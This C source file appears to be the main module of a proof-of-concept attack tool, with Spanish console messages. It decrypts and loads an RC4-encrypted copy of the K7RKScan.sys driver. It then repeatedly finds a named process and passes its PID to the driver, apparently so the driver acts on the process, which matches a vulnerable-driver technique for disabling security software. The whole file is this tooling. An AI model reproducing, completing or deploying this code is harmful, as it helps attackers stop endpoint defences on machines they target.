#include "K7RKScan.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <tlhelp32.h>
#include <wchar.h>

static const WCHAR   K7EncryptedName[] = L"K7RKScan_cifrado.sys";
static const WCHAR   K7TempName[]      = L"K7RKScan_tmp.sys";
static const WCHAR   K7MutexName[]     = L"Global\\K7RKScanPoc";
static volatile LONG StopRequested     = FALSE;

static BOOL WINAPI ConsoleSignal( DWORD Signal )
{
    if ( Signal != CTRL_C_EVENT && Signal != CTRL_BREAK_EVENT )
    {
        return FALSE;
    }

    InterlockedExchange( &StopRequested, TRUE );
    return TRUE;
}

static DWORD FindPid( const WCHAR* Name )
{
    PROCESSENTRY32W Entry = { 0 };
    HANDLE          Snapshot;
    DWORD           Pid = 0;

    Snapshot = CreateToolhelp32Snapshot( TH32CS_SNAPPROCESS, 0 );
    if ( Snapshot == INVALID_HANDLE_VALUE )
    {
        printf( "[-] No se pudo enumerar procesos (%lu).\n", GetLastError() );
        return 0;
    }

    Entry.dwSize = sizeof( Entry );
    Process32FirstW( Snapshot, &Entry );

    do
    {
        if ( lstrcmpiW( Entry.szExeFile, Name ) == 0 )
        {
            Pid = Entry.th32ProcessID;
            break;
        }
    }
    while ( Process32NextW( Snapshot, &Entry ) != FALSE );

    CloseHandle( Snapshot );
    return Pid;
}

int main( int Argc, char* Argv[] )
{
    WCHAR  TargetName[MAX_PATH] = { 0 };
    WCHAR  SourcePath[MAX_PATH] = { 0 };
    WCHAR  TempPath[MAX_PATH]   = { 0 };
    WCHAR* LastSlash;
    HANDLE Instance;
    HANDLE Device = INVALID_HANDLE_VALUE;
    DWORD  KeySize;
    DWORD  TempSize;
    DWORD  Pid;
    int    Result = EXIT_FAILURE;

    if ( Argc != 3 || Argv[1][0] == '\0' || Argv[2][0] == '\0' ||
         MultiByteToWideChar( CP_ACP, MB_ERR_INVALID_CHARS, Argv[1], -1,
                              TargetName, ARRAYSIZE( TargetName ) ) == 0 )
    {
        printf( "Uso: %s <proceso.exe> <clave RC4>\n", Argv[0] );
        return EXIT_FAILURE;
    }

    KeySize = ( DWORD ) strlen( Argv[2] );

    Instance = CreateMutexW( NULL, FALSE, K7MutexName );
    if ( Instance == NULL || GetLastError() == ERROR_ALREADY_EXISTS )
    {
        printf( "[-] Ya existe otra instancia de K7RKScan.\n" );
        if ( Instance != NULL )
        {
            CloseHandle( Instance );
        }
        return EXIT_FAILURE;
    }

    SetConsoleCtrlHandler( ConsoleSignal, TRUE );

    GetModuleFileNameW( NULL, SourcePath, ARRAYSIZE( SourcePath ) );
    LastSlash = wcsrchr( SourcePath, L'\\' );
    memcpy( LastSlash + 1, K7EncryptedName, sizeof( K7EncryptedName ) );

    TempSize = GetTempPathW( ARRAYSIZE( TempPath ), TempPath );
    memcpy( TempPath + TempSize, K7TempName, sizeof( K7TempName ) );

    DriverUnload( TempPath );
    if ( DriverLoad( SourcePath, TempPath,
                     ( const BYTE* ) Argv[2], KeySize ) == FALSE )
    {
        goto JBClean;
    }

    Device = DriverOpen();
    if ( Device == INVALID_HANDLE_VALUE )
    {
        goto JBClean;
    }

    printf( "[+] Objetivo: %ls\n", TargetName );
    printf( "[.] Pulsa ESC o Ctrl+C para salir.\n" );

    while ( InterlockedCompareExchange( &StopRequested, FALSE, FALSE ) == FALSE )
    {
        if ( GetAsyncKeyState( VK_ESCAPE ) != 0 )
        {
            InterlockedExchange( &StopRequested, TRUE );
            break;
        }

        Pid = FindPid( TargetName );
        if ( Pid != 0 )
        {
            DriverSendPid( Device, Pid );
        }

        Sleep( 1000 );
    }

    Result = EXIT_SUCCESS;

JBClean:
    if ( Device != INVALID_HANDLE_VALUE )
    {
        CloseHandle( Device );
    }

    DriverUnload( TempPath );
    SetConsoleCtrlHandler( ConsoleSignal, FALSE );
    CloseHandle( Instance );
    return Result;
}
